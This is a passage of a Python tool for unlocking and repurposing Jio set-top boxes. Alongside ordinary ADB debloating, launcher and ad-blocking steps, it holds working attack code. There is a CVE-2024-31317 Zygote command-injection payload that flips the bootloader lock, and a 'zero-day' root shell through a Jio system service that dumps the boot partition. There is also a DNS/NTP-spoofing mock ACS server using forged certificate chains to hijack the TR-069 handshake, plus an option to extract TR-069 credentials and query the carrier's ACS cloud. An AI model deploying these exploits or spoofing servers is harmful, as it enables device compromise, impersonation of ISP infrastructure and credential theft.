    print(f"{YELLOW}{BOLD}          STARTING 1-CLICK COMPLETE REPURPOSING WORKFLOW              {NC}")
    print(f"{YELLOW}{BOLD}======================================================================{NC}")

    # 1. Device Provisioning & ADB Port Persistence
    print(f"\n{CYAN}[1/10] Configuring Provisioning, Developer Options & ADB Persistence...{NC}")
    adb_shell("settings put global device_provisioned 1", target)
    adb_shell("settings put secure user_setup_complete 1", target)
    adb_shell("settings put global development_settings_enabled 1", target)
    adb_shell("settings put global install_non_market_apps 1", target)
    adb_shell("setprop persist.adb.tcp.port 5555", target)
    adb_shell("setprop persist.service.adb.enable 1", target)
    adb_shell("settings put global adb_enabled 1", target)
    print(f"  {GREEN}[✓] Settings and ADB port 5555 persistence configured.{NC}")

    # 2. Neutralize stock TR-069 client
    print(f"\n{CYAN}[2/10] Neutralizing Stock TR-069 Phone-Home Client...{NC}")
    adb_shell("cmd appops set com.jio.tr069client RUN_IN_BACKGROUND ignore", target)
    adb_shell("cmd appops set com.jio.tr069client RUN_ANY_IN_BACKGROUND ignore", target)
    adb_shell("pm disable-user --user 0 com.jio.tr069client", target)
    print(f"  {GREEN}[✓] Stock TR-069 client permanently deactivated.{NC}")

    # 3. Restore System Package Installer
    print(f"\n{CYAN}[3/10] Restoring Android Package Installer...{NC}")
    for p in ["com.android.packageinstaller", "com.google.android.packageinstaller"]:
        adb_shell(f"cmd package install-existing {p}", target)
        adb_shell(f"pm enable {p}", target)
    pkg_inst = os.path.join(APKS_DIR, "PackageInstaller.apk")
    if os.path.exists(pkg_inst):
        adb(f'install -r -d -g "{pkg_inst}"', target)
    print(f"  {GREEN}[✓] Native Package Installer is ready.{NC}")

    # 4. Choose & Install TV Launcher
    print(f"\n{CYAN}[4/10] Selecting & Installing Leanback TV Launcher...{NC}")
    if auto:
        l_choice = "1"
        print("  [Auto-Mode] Selected TV Home Launcher (Default: Clean, 100% stable, no blank screen).")
    else:
        print("  1) TV Home Launcher (RECOMMENDED: Clean Leanback launcher with HomeKeeper, instant boot, NO blank screen)")
        print("  2) Projectivy Launcher (Google TV style channel rows)")
        print("  3) Monet Launcher (Ultra-lightweight Material You grid, ~35MB RAM)")
        l_choice = input("  Select Launcher [1-3, default: 1]: ").strip() or "1"

    launcher_map = {
        "1": ("TVHome.apk", "com.atroc.tvhome", "com.atroc.tvhome/.MainActivity", "com.atroc.tvhome/.HomeKeeper"),
        "2": ("ProjectivyLauncher.apk", "com.spocky.projengmenu", "com.spocky.projengmenu/.ui.home.MainActivity", "com.spocky.projengmenu/.services.ProjectivyAccessibilityService"),
        "3": ("monet-launcher.apk", "com.klevico.monet", "com.klevico.monet/.HomeActivity", "com.klevico.monet/.LauncherAccessibilityService"),
    }
    apk_name, pkg, act, acc = launcher_map.get(l_choice, launcher_map["1"])
    apk_path = os.path.join(APKS_DIR, apk_name)
    if os.path.exists(apk_path):
        print(f"  Installing {apk_name}...")
        adb(["install", "-r", "-d", "-t", "-g", apk_path], target=target, timeout=180)
        print(f"  {GREEN}[✓]{NC} {apk_name} Installed.")
        adb_shell(f"pm enable {pkg}", target)
        adb_shell(f"cmd package set-home-activity {act}", target)
        adb_shell(f"cmd appops set {pkg} SYSTEM_ALERT_WINDOW allow", target)
        adb_shell(f"settings put secure enabled_accessibility_services {acc}", target)
        adb_shell("settings put secure accessibility_enabled 1", target)
        adb_shell(f"am start -n {act}", target)
        time.sleep(2)
        print(f"  {GREEN}[✓]{NC} Default Home set and active: {pkg}")

    # 5. Permanently Suppress Stock Jio Lock Launchers
    print(f"\n{CYAN}[5/10] Permanently Suppressing Stock Jio Lock Launchers...{NC}")
    for stock_pkg in [
        "com.jio.media.stb.ondemand.home",
        "com.jio.media.stb.ondemand",
        "com.iwedia.ui.rjio.launcher.reliance",
        "com.jio.media.stblauncher",
        "com.jio.jiolauncher",
        "com.google.android.tvlauncher"
    ]:
        adb_shell(f"pm disable-user --user 0 {stock_pkg}", target)
        adb_shell(f"am force-stop {stock_pkg}", target)
    
    # Re-launch target launcher to ensure SurfaceFlinger brings it to the top
    adb_shell(f"am start -n {act}", target)
    adb_shell("input keyevent KEYCODE_HOME", target)
    print(f"  {GREEN}[✓]{NC} Stock lock launchers deactivated across reboots.")

    # 6. Sideload ALL Companion TV APKs from apks folder
    print(f"\n{CYAN}[6/10] Scanning & Installing ALL Bundled Android TV APKs...{NC}")
    # Ensure package installer is present
    adb_shell("cmd package install-existing com.android.packageinstaller", target)
    adb_shell("pm enable com.android.packageinstaller", target)

    all_apks = sorted([f for f in os.listdir(APKS_DIR) if f.lower().endswith(".apk")])
    if "PackageInstaller.apk" in all_apks:
        all_apks.remove("PackageInstaller.apk")
        all_apks.insert(0, "PackageInstaller.apk")

    print(f"  [*] Discovered {len(all_apks)} APK files in apks/ directory.")
    success_cnt = 0
    for idx, apk_file in enumerate(all_apks, 1):
        p = os.path.join(APKS_DIR, apk_file)
        size_kb = os.path.getsize(p) // 1024
        print(f"  [{idx}/{len(all_apks)}] Installing {apk_file} ({size_kb} KB)...")
        res = adb(["install", "-r", "-d", "-t", "-g", p], target=target, timeout=180)
        if "success" in res.lower():
            print(f"      {GREEN}[✓] Success: {apk_file}{NC}")
            success_cnt += 1
        else:
            print(f"      {YELLOW}[i] Result: {res.strip()}{NC}")

    print(f"  {GREEN}[✓] APK Installation Finished: {success_cnt}/{len(all_apks)} installed.{NC}")

    # Grant App Store and installer permissions
    for s_pkg in [
        "io.github.vvb2060.packageinstaller",
        "com.aurora.store",
        "cm.aptoidetv.pt",
        "com.aefyr.sai",
        "com.github.bndeff.openshelf",
        "com.spocky.projengmenu",
        "com.android.packageinstaller"
    ]:
        adb_shell(f"cmd appops set {s_pkg} REQUEST_INSTALL_PACKAGES allow", target)

    # Secure settings & overlay permissions
    for p_pkg in ["com.atroc.tvhome", "com.spocky.projengmenu", "io.github.sds100.keymapper", "com.klevico.monet"]:
        adb_shell(f"pm grant {p_pkg} android.permission.WRITE_SECURE_SETTINGS", target)
        adb_shell(f"cmd appops set {p_pkg} SYSTEM_ALERT_WINDOW allow", target)

    # Preserve and merge all essential accessibility services safely
    services_to_enable = [
        acc,
        "com.atroc.tvhome/.HomeKeeper",
        "io.github.lucifer7535.micbridge/.service.VoiceAccessibilityService",
        "io.github.sds100.keymapper/.service.KeyMapperAccessibilityService"
    ]
    cur_acc = adb_shell("settings get secure enabled_accessibility_services", target).strip()
    acc_set = set(s for s in cur_acc.split(":") if s and s != "null")
    for s in services_to_enable:
        if s:
            acc_set.add(s)
    adb_shell(f"settings put secure enabled_accessibility_services {':'.join(sorted(acc_set))}", target)
    adb_shell("settings put secure accessibility_enabled 1", target)
    print(f"  {GREEN}[✓] App Store permissions & System capabilities configured.{NC}")

    # 7. Safe Bloatware Debloating
    print(f"\n{CYAN}[7/10] Purging Jio Ads, Telemetry & Background Updaters...{NC}")
    removed = 0
    for b_pkg in SAFE_DEBLOAT_PACKAGES:
        adb_shell(f"pm suspend --user 0 {b_pkg}", target)
        res = adb_shell(f"pm uninstall --user 0 {b_pkg}", target)
        if "success" in res.lower():
            removed += 1
    print(f"  {GREEN}[✓]{NC} Purged {removed} bloatware packages safely.")

    # 8. System Visual Tweaks (Force Dark Mode)
    print(f"\n{CYAN}[8/10] Enforcing Permanent Android TV Dark Mode...{NC}")
    adb_shell("cmd uimode night yes", target)
    adb_shell("settings put secure ui_night_mode 2", target)
    print(f"  {GREEN}[✓] Dark Mode Enforced.{NC}")

    # 9. Kill Jio Pre-Roll Ads & Banners
    print(f"\n{CYAN}[9/10] Applying Jio Pre-Roll Video Ad-Killer & Clean UI Patches...{NC}")
    run_ad_killer(target)

    # 10. Configure Remote Hotkeys & Finalize Home Screen
    print(f"\n{CYAN}[10/10] Mapping Remote Hotkeys & Returning to Home Screen...{NC}")
    configure_remote_hotkeys(target, launcher_pkg=pkg)
    adb_shell(f"am start -n {act}", target)
    time.sleep(1)
    adb_shell("input keyevent KEYCODE_HOME", target)

    print(f"\n{GREEN}{BOLD}======================================================================{NC}")
    print(f"{GREEN}{BOLD}      🎉 CONGRATULATIONS! YOUR JIO STB IS FULLY REPURPOSED! 🎉        {NC}")
    print(f"{GREEN}{BOLD}======================================================================{NC}\n")

# ==============================================================================
# 5. ADVANCED: STAGE 2 BOOTLOADER UNLOCK (CVE-2024-31317)
# ==============================================================================

def run_bootloader_unlock(target):
    print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
    print(f"{YELLOW}{BOLD}      STAGE 2: BOOTLOADER UNLOCK (CVE-2024-31317 + Amlogic HIDL)      {NC}")
    print(f"{YELLOW}{BOLD}======================================================================{NC}")

    jar_path = os.path.join(JARS_DIR, "bootenv.jar")
    if not os.path.exists(jar_path):
        print(f"{RED}[✗] Error: bootenv.jar not found in {JARS_DIR}!{NC}")
        return

    patch = adb_shell("getprop ro.build.version.security_patch", target).strip()
    print(f"[*] Device Security Patch Level: {patch}")
    if patch and patch >= "2024-06-01":
        print(f"{RED}[!] WARNING: CVE-2024-31317 was patched in the June 2024 ASB.{NC}")
        print(f"    Your device patch is {patch} (>= 2024-06-01). The exploit may fail.")
        ans = input("    Do you want to force attempt anyway? (y/N): ").strip().lower()
        if ans != 'y':
            print("Aborted.")
            return

    with open(jar_path, "rb") as f:
        jar_b64 = base64.b64encode(f.read()).decode("ascii")

    cmd = f"echo {jar_b64} | base64 -d > /cache/be.jar && CLASSPATH=/cache/be.jar:/vendor/framework/droidlogic.jar /system/bin/app_process / BootEnv set lock 10100000"

    payload = (
        f"LClass1;->method1(\n14\n--runtime-args\n--setuid=1000\n--setgid=1000\n--setgroups=1000\n"
        f"--runtime-flags=43267\n--target-sdk-version=29\n--nice-name=bootenv31317\n--invoke-with\n"
        f"{cmd} ;\n--app-data-dir=/data/user/0/com.android.tv.settings\n"
        f"--seinfo=platform:system_app:targetSdkVersion=29:complete\n"
        f"--package-name=com.android.tv.settings\nandroid.app.ActivityThread"
    )

    print("[*] Injecting CVE-2024-31317 payload into settings...")
    adb_shell(f'settings put global hidden_api_blacklist_exemptions "{payload}"', target)
    
    print("[*] Triggering Zygote fork via Activity launch...")
    adb_shell("am start -n com.android.tv.settings/.MainSettings", target)
    time.sleep(3)

    print("[*] Cleaning up injection setting...")
    adb_shell("settings delete global hidden_api_blacklist_exemptions", target)

    print(f"\n{GREEN}[✓] Bootloader lock bitmask flipped to 10100000 (UNLOCKED)!{NC}")
    print("[*] Rebooting STB to fastboot bootloader to verify...")
    adb("reboot bootloader", target)
    print("\nCheck fastboot status using: fastboot getvar unlocked")

# ==============================================================================
# 6. ADVANCED: ROOT SHELL & MAGISK BOOT DUMPER (sdknativeservice)
# ==============================================================================

def run_root_boot_dumper(target):
    print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
    print(f"{YELLOW}{BOLD}   ZERO-DAY ROOT SHELL & BOOT DUMPER (com.jio.sdk.sdknativeservice)   {NC}")
    print(f"{YELLOW}{BOLD}======================================================================{NC}")

    jar_path = os.path.join(JARS_DIR, "rootshell2.jar")
    if not os.path.exists(jar_path):
        print(f"{RED}[✗] Error: rootshell2.jar not found in {JARS_DIR}!{NC}")
        return

    svc_chk = adb_shell("service check com.jio.sdk.sdknativeservice", target)
    if "found" not in svc_chk.lower():
        print(f"{RED}[✗] sdknativeservice is not running. Re-enabling...{NC}")
        adb_shell("pm enable com.jio.sdk", target)

    print("[*] Pushing rootshell2.jar to STB...")
    adb(f'push "{jar_path}" /data/local/tmp/rootshell2.jar', target)

    slot = adb_shell("getprop ro.boot.slot_suffix", target).strip() or "_a"
    part = f"boot{slot}"
    block_dev = f"/dev/block/by-name/{part}"
    print(f"[*] Detected Active Slot: {slot} (Partition: {block_dev})")

    out_file = os.path.join(BASE_DIR, f"boot{slot}.img")
    print(f"[*] Executing root command: dd {block_dev} -> /data/local/tmp/boot.img ...")
    adb_shell(f"CLASSPATH=/data/local/tmp/rootshell2.jar /system/bin/app_process / RootShell2 -c \"dd if={block_dev} of=/data/local/tmp/boot.img bs=4096\"", target)
    time.sleep(2)

    print(f"[*] Pulling boot.img to PC ({out_file})...")
    adb(f'pull /data/local/tmp/boot.img "{out_file}"', target)
    adb_shell("rm -f /data/local/tmp/boot.img /data/local/tmp/rootshell2.jar", target)

    if os.path.exists(out_file) and os.path.getsize(out_file) > 1000000:
        print(f"\n{GREEN}{BOLD}[✓] SUCCESS! Boot partition extracted to: {out_file} ({os.path.getsize(out_file)} bytes){NC}")
    else:
        print(f"{RED}[!] Failed to extract boot.img. Check SELinux mode or slot name.{NC}")

# ==============================================================================
# 6. ADVANCED TOOLS: AD-KILLER, JIOSTORE WORKFLOW, HOTKEYS & CREDENTIALS
# ==============================================================================

def run_ad_killer(target):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  🛑 JIO STB AD-KILLER (KILL 15s PRE-ROLL VIDEO ADS & BANNERS)       {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}\n")
    
    print("[*] Patching 'launcher_config' to eliminate video pre-rolls & banner promos...")
    launcher_updates = {
        "disable_preroll_video": True,
        "pre_roll_ads": 0,
        "sigly_event": False,
        "jio_ads_promotion": 0,
        "other_ads_promotion": 0,
        "isPreroll_info_enabled": False,
        "disable_preroll_analytics": True
    }
    
    raw_l = adb_shell("settings get global launcher_config", target)
    try:
        data_l = json.loads(raw_l) if raw_l and raw_l != "null" else {}
    except Exception:
        data_l = {}
    data_l.update(launcher_updates)
    json_l = json.dumps(data_l, separators=(',', ':'))
    adb_shell(f'settings put global launcher_config "{json_l}"', target)
    print(f"  {GREEN}[✓] launcher_config patched (Pre-rolls & Banners disabled).{NC}")

    print("[*] Patching 'stb_config' to eliminate screensaver promotional posters...")
    stb_updates = {
        "stb_dream_source_ads": 0,
        "stb_dream_source_show": 0
    }
    raw_s = adb_shell("settings get global stb_config", target)
    try:
        data_s = json.loads(raw_s) if raw_s and raw_s != "null" else {}
    except Exception:
        data_s = {}
    data_s.update(stb_updates)
    json_s = json.dumps(data_s, separators=(',', ':'))
    adb_shell(f'settings put global stb_config "{json_s}"', target)
    print(f"  {GREEN}[✓] stb_config patched (Screensaver promos disabled).{NC}")

    print(f"\n{GREEN}[✓] Ad-killing patches applied successfully to STB {target}!{NC}\n")

def manage_jiostore_apps(target):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  🛍️ JIOSTORE & NON-GMS APP MANAGEMENT (Zee5, SonyLIV, SunNXT)        {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}")
    print("  [1] ⚡ Install & Freeze Workflow (RECOMMENDED: Temporarily unfreezes")
    print("         JioStore -> Install apps on TV -> Re-freeze to prevent bloat)")
    print("  [2] 🔓 Enable JioStore Permanently (Allow background services)")
    print("  [3] ❄️  Freeze / Disable JioStore (Block all background pushes & telemetry)")
    print("  [4] 📖 microG GmsCore Guide (Run generic APKMirror apps without crash)")
    print("  [0] Back to Menu")

    ch = input("\nEnter Option [0-4, default: 1]: ").strip() or "1"
    if ch == "1":
        print(f"\n[*] Enabling com.jio.store on {target}...")
        adb_shell("pm enable com.jio.store", target)
        print("[*] Launching JioStore on TV screen...")
        adb_shell("am start -n com.jio.store/.MainActivity", target)
        print(f"\n{YELLOW}{BOLD}>> ACTION ON YOUR TV SCREEN: Use remote to install Zee5, SonyLIV, etc. <<{NC}")
        input(">> When you finish installing apps, press ENTER here to freeze JioStore... ")
        print("[*] Freezing com.jio.store to prevent background bloatware...")
        adb_shell("pm disable-user --user 0 com.jio.store", target)
        adb_shell("am force-stop com.jio.store", target)
        print(f"{GREEN}[✓] SUCCESS: JioStore frozen! Your installed apps will work permanently with ZERO bloat.{NC}\n")
    elif ch == "2":
        adb_shell("pm enable com.jio.store", target)
        print(f"{GREEN}[✓] com.jio.store permanently enabled on {target}.{NC}")
    elif ch == "3":
        adb_shell("pm disable-user --user 0 com.jio.store", target)
        adb_shell("am force-stop com.jio.store", target)
        print(f"{GREEN}[✓] com.jio.store frozen / disabled on {target}.{NC}")
    elif ch == "4":
        print("\n  --- microG GmsCore Compatibility ---")
        print("  1. Download microG GmsCore APK from https://microg.org/download.html")
        print("  2. Install via: adb install -r com.google.android.gms-*.apk")
        print("  3. Generic TV apps from APKMirror / Aptoide TV will run without crashing!\n")

def configure_remote_hotkeys(target, launcher_pkg="com.atroc.tvhome"):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  🎮 REMOTE HOTKEY REMAPPER (Netflix, Hotstar, Prime Keys)             {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}\n")

    config_data = {
        "keys": [
            {"keyCode": 137, "action": "launch_app", "packageName": launcher_pkg},
            {"keyCode": 138, "action": "launch_app", "packageName": "cm.aptoidetv.pt"},
            {"keyCode": 134, "action": "launch_app", "packageName": "com.user.androidsettings"},
            {"keyCode": 141, "action": "launch_app", "packageName": "com.jio.media.jiotvplus"},
            {"keyCode": 142, "action": "launch_app", "packageName": "com.hamondev.shevery"}
        ]
    }
    tmp_path = os.path.join(BASE_DIR, "config_tmp.json")
    with open(tmp_path, "w", encoding="utf-8") as f:
        json.dump(config_data, f, indent=2)

    for pkg_dir in ["com.gathin.tvhome", "com.atroc.tvhome"]:
        remote_dir = f"/sdcard/Android/data/{pkg_dir}/files"
        adb_shell(f"mkdir -p {remote_dir}", target)
        adb(["push", tmp_path, f"{remote_dir}/config.json"], target=target)
    if os.path.exists(tmp_path):
        os.remove(tmp_path)

    # Safely merge accessibility services without wiping HomeKeeper or Voice
    cur_acc = adb_shell("settings get secure enabled_accessibility_services", target).strip()
    acc_set = set(s for s in cur_acc.split(":") if s and s != "null")
    for s in [
        "com.atroc.tvhome/.HomeKeeper",
        "io.github.lucifer7535.micbridge/.service.VoiceAccessibilityService",
        "io.github.sds100.keymapper/.service.KeyMapperAccessibilityService"
    ]:
        acc_set.add(s)
    adb_shell(f"settings put secure enabled_accessibility_services {':'.join(sorted(acc_set))}", target)
    adb_shell("settings put secure accessibility_enabled 1", target)
    adb_shell("am force-stop com.gathin.tvhome", target)

    print(f"{GREEN}[✓] Remote Hotkey Mapping Applied successfully!{NC}")
    print("    - Netflix Key (137)  -> Default Home Launcher")
    print("    - Hotstar Key (138)  -> Aptoide TV App Store")
    print("    - Prime Key (134)    -> Native Android Settings")
    print("    - JioTV+ Key (141)   -> JioTV+ Live Channels")
    print("    - Raw Mic Key (231)  -> Preserved for Voice Remote\n")

def extract_and_query_credentials(target):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  🔑 EXTRACT TR-069 CREDENTIALS & QUERY JIO ACS CLOUD                {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}\n")
    try:
        import dump_credentials
        dump_credentials.main()
    except Exception as e:
        print(f"{RED}[!] Error extracting credentials: {e}{NC}")

# ==============================================================================
# 7. CONNECTION MODES & WORKFLOW MANAGER
# ==============================================================================

def start_lab_subsystem(service_ip="192.168.50.1", client_ip="192.168.50.2", start_dhcp=True):
    _lab_running.set()
    threads = []

    # 1. DHCP
    if start_dhcp:
        try:
            s_dhcp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s_dhcp.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s_dhcp.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            s_dhcp.bind(("0.0.0.0", 67))
            t = threading.Thread(target=dhcp_loop, args=(s_dhcp, service_ip, client_ip), daemon=True)
            t.start(); threads.append(t)
            print(f"  {GREEN}[✓]{NC} DHCP Server active on UDP port 67 ({service_ip} -> {client_ip})")
        except Exception as e:
            print(f"  {YELLOW}[!]{NC} DHCP port 67 in use or unavailable: {e}")

    # 2. DNS
    dns_started = False
    for bind_target in ["0.0.0.0", service_ip]:
        if dns_started: break
        try:
            s_dns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s_dns.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s_dns.bind((bind_target, 53))
            t = threading.Thread(target=dns_loop, args=(s_dns, service_ip), daemon=True)
            t.start(); threads.append(t)
            print(f"  {GREEN}[✓]{NC} DNS Server active on UDP port 53 (Bound to {bind_target}) -> Spoofs acs.oss.jio.com -> {service_ip}")
            dns_started = True
        except Exception as e:
            pass
    if not dns_started:
        print(f"  {YELLOW}[!]{NC} Notice: UDP Port 53 could not be bound directly (Ensure Windows ICS/Hotspot is paused).")

    # 3. NTP
    try:
        s_ntp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s_ntp.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s_ntp.bind(("0.0.0.0", 123))
        t = threading.Thread(target=ntp_loop, args=(s_ntp,), daemon=True)
        t.start(); threads.append(t)
        print(f"  {GREEN}[✓]{NC} NTP Server active on UDP port 123 (Forces 2026 cert timestamp)")
    except Exception as e:
        print(f"  {YELLOW}[!]{NC} NTP port 123 unavailable: {e}")

    # 4. HTTP 204
    t = threading.Thread(target=http_portal_loop, args=(80,), daemon=True)
    t.start(); threads.append(t)
    print(f"  {GREEN}[✓]{NC} HTTP Portal active on TCP port 80 (Captive 204 & AES netcheck)")

    # 5. DoT Blocker
    t = threading.Thread(target=dot_blocker_loop, args=(853,), daemon=True)
    t.start(); threads.append(t)

    # 6. Mock ACS Ports (:8443 serving RILROOTCA acs_chain, :9443 serving RILROOTCA acs_chain, :7443 serving forged_chain)
    cert_8443 = ACS_CHAIN_CERT if os.path.exists(ACS_CHAIN_CERT) else FORGED_CHAIN_CERT
    cert_9443 = ACS_CHAIN_CERT if os.path.exists(ACS_CHAIN_CERT) else FORGED_CHAIN_CERT
    cert_7443 = FORGED_CHAIN_CERT if os.path.exists(FORGED_CHAIN_CERT) else ACS_CHAIN_CERT
    
    t1 = threading.Thread(target=mock_acs_port_server, args=(8443, cert_8443), daemon=True)
    t1.start(); threads.append(t1)
    t2 = threading.Thread(target=mock_acs_port_server, args=(9443, cert_9443), daemon=True)
    t2.start(); threads.append(t2)
    t3 = threading.Thread(target=mock_acs_port_server, args=(7443, cert_7443), daemon=True)
    t3.start(); threads.append(t3)
    print(f"  {GREEN}[✓]{NC} Standalone Zero-401 Mock ACS active on ports 8443, 9443, 7443")
    return threads

def stop_lab_subsystem():
    _lab_running.clear()

def ensure_dependencies():
    """Checks and automatically installs any missing Python packages quietly."""
    missing = []
    try:
        import Crypto
    except ImportError:
        missing.append("pycryptodome")
    try:
        import requests
    except ImportError:
        missing.append("requests")

    if missing:
        print(f"\n{CYAN}[*] Checking dependencies... Auto-installing missing packages: {', '.join(missing)}{NC}")
        try:
            req_file = os.path.join(BASE_DIR, "requirements.txt")
            cmd = [sys.executable, "-m", "pip", "install"]
            if os.path.exists(req_file):
                cmd.extend(["-r", req_file])
            else:
                cmd.extend(missing)
            cmd.extend(["--disable-pip-version-check"])
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
            if res.returncode == 0:
                print(f"  {GREEN}[✓] Dependencies installed successfully!{NC}\n")
            else:
                print(f"  {YELLOW}[!] Notice: Pip install returned code {res.returncode}. Using built-in fallbacks.{NC}\n")
        except Exception as e:
            print(f"  {YELLOW}[!] Notice: Pip unavailable ({e}). Continuing with built-in zero-dependency fallbacks.{NC}\n")

def print_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{CYAN}{BOLD}")
    print("╔════════════════════════════════════════════════════════════════════════╗")
    print("║            MRvidh_STB All-in-One Master Repurposing Workstation        ║")
    print("║            Zero-Dependency Pure-Python Edition (No Docker/WSL)         ║")
    print("║                     Created by : MRVIDH                                ║")
    print("║             YouTube : www.youtube.com/@mrvidh                          ║")
    print("╚════════════════════════════════════════════════════════════════════════╝")
    print(f"{NC}")

def main():
    ensure_dependencies()
    ensure_adb_keys()
    is_auto = "--auto" in sys.argv or "-y" in sys.argv
    cli_mode = None
    for arg in sys.argv[1:]:
        if arg in ("--ethernet", "-e", "ethernet"):
            cli_mode = "2"
        elif arg in ("--router", "-r", "router"):
            cli_mode = "1"
        elif arg.isdigit() and int(arg) in range(0, 11):
            cli_mode = arg

    active_eth_adapter = None

    while True:
        print_banner()

        if cli_mode is not None:
            mode = cli_mode
            cli_mode = None  # Consume CLI mode on first pass
        elif is_auto:
            mode = "1"
        else:
            print(f"{YELLOW}{BOLD}STEP 1: SELECT OPERATION MODE:{NC}")
            print("  [1] ⚡ 1-Click Fully Automatic (Router / LAN Auto-Detect & Unlock) [RECOMMENDED]")
            print("  [2] 🔌 Direct P2P Ethernet Cable (Isolated Lab - 192.168.50.1/192.168.50.2)")
            print("  [3] 📱 Existing ADB Connection (Already Unlocked or USB Debugging Cable)")
            print("  [4] 🩺 Pre-Flight Diagnostics & Health Check (Doctor Mode)")
            print("  [5] 📦 Sideload / Update ALL APKs from apks folder (Direct 1-Click)")
            print("  [6] ⚡ Root & Bootloader Unlock (Magisk boot.img / Live Root Shell / Fastboot)")
            print("  [7] 🛑 Kill Jio TV Pre-Roll Ads & Banners (Settings.Global Patch)")
            print("  [8] 🛍️ JioStore 'Install & Freeze' Workflow (Safe Zee5/SonyLIV)")
            print("  [9] 🎮 Remote Hotkey Remapper (Netflix/Hotstar/Prime Keys)")
            print("  [10] 🔑 Extract TR-069 Credentials & Query Jio ACS Cloud")
            print("  [0] Exit")

            mode = input("\nEnter Connection Mode [0-10, default: 1]: ").strip() or "1"

        if mode == "0":
            if active_eth_adapter:
                try:
                    import direct_ethernet
                    direct_ethernet.restore_ethernet_dhcp(active_eth_adapter)
                except Exception:
                    pass
            print("Goodbye!")
            break

        target_device = None

        if mode == "1":
            print(f"\n{CYAN}{BOLD}--- ⚡ 1-CLICK FULLY AUTOMATIC UNLOCK & REPURPOSE ---{NC}")
            lan_ips = get_active_lan_ips()
            pc_ip = lan_ips[0] if lan_ips else "192.168.1.112"
            for ip in lan_ips:
                if ip.startswith("192.168.1.") or ip.startswith("192.168.0.") or ip.startswith("192.168.29."):
                    pc_ip = ip
                    break

            print(f"[*] PC LAN Service IP: {CYAN}{BOLD}{pc_ip}{NC}")

            # Check if an authorized ADB device is ALREADY connected
            existing = get_connected_adb_devices()
            if existing:
                target_device = existing[0]
                print(f"\n{GREEN}[✓] Active ADB device detected immediately: {CYAN}{target_device}{NC}!")
            else:
                print(f"[*] Starting Zero-401 Mock ACS and DNS listeners (Spoofing -> {pc_ip})...")
                start_lab_subsystem(service_ip=pc_ip, client_ip=None, start_dhcp=False)

                print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
                print(f"{YELLOW}{BOLD}👉 ACTION REQUIRED: COLD POWER-CYCLE (REBOOT) THE JIO STB NOW!        {NC}")
                print(f"{YELLOW}{BOLD}   1. Unplug the 12V DC power plug from the back of the STB.          {NC}")
                print(f"{YELLOW}{BOLD}   2. Wait 5 seconds, then plug it back in.                           {NC}")
                print(f"{YELLOW}{BOLD}   3. The STB will automatically handshake & unlock in seconds!       {NC}")
                print(f"{YELLOW}{BOLD}======================================================================{NC}\n")

                target_device = wait_for_adb(None, max_wait_sec=180)
                stop_lab_subsystem()

        elif mode == "2":
            print(f"\n{CYAN}{BOLD}--- MODE 2: DIRECT P2P ETHERNET UNLOCK ---{NC}")
            try:
                import direct_ethernet
            except ImportError:
                print(f"{RED}[!] Error: direct_ethernet.py not found in script directory.{NC}")
                input("\nPress Enter to return to menu...")
                continue

            if not direct_ethernet.is_admin():
                direct_ethernet.elevate_admin()
                continue

            print("[*] Configuring Direct Ethernet Interface & resolving adapter conflicts...")
            active_eth_adapter = direct_ethernet.setup_p2p_ethernet()
            if not active_eth_adapter:
                input("\nPress Enter to return to menu...")
                continue

            start_lab_subsystem(service_ip="192.168.50.1", client_ip="192.168.50.2", start_dhcp=True)

            print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
            print(f"{YELLOW}{BOLD}👉 ACTION REQUIRED: COLD POWER-CYCLE (REBOOT) THE JIO STB NOW!        {NC}")
            print(f"{YELLOW}{BOLD}   1. Ensure the RJ45 Ethernet cable is plugged into PC and Jio STB.  {NC}")
            print(f"{YELLOW}{BOLD}   2. Unplug the physical 12V DC power cord from the back of the STB. {NC}")
            print(f"{YELLOW}{BOLD}   3. Wait 5 seconds, then plug it back in.                           {NC}")
            print(f"{YELLOW}{BOLD}   4. STB will handshake on 192.168.50.2 and unlock ADB!              {NC}")
            print(f"{YELLOW}{BOLD}======================================================================{NC}\n")

            target_device = wait_for_adb("192.168.50.2", max_wait_sec=180)
            stop_lab_subsystem()

            if not target_device or not is_adb_connected(target_device):
                print(f"\n{YELLOW}[!] Direct Ethernet handshake timed out.{NC}")
                ans = input("    Restore Ethernet adapter back to Router DHCP now? [Y/n]: ").strip().lower()
                if ans != "n":
                    direct_ethernet.restore_ethernet_dhcp(active_eth_adapter)
                    active_eth_adapter = None

        elif mode == "3":
            target_device = wait_for_adb(None, max_wait_sec=15)

        elif mode == "4":
            for p, name in [(53, "DNS UDP"), (67, "DHCP UDP"), (123, "NTP UDP"), (80, "HTTP TCP"), (8443, "Mock ACS TLS TCP"), (9443, "Mock ACS TLS 9443"), (5555, "ADB Port")]:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM if "UDP" in name else socket.SOCK_STREAM)
                    s.settimeout(0.5)
                    s.bind(("0.0.0.0", p))
                    s.close()
                    print(f"  {GREEN}[AVAILABLE]{NC} Port {p:5d} ({name})")
                except Exception:
                    print(f"  {YELLOW}[IN USE / RESTRICTED]{NC} Port {p:5d} ({name})")
            arps = get_arp_jio_stbs()
            print(f"\n[*] Discovered Jio STBs on LAN: {len(arps)}")
            for ip, mac in arps:
                print(f"    - IP: {ip} | MAC: {mac}")
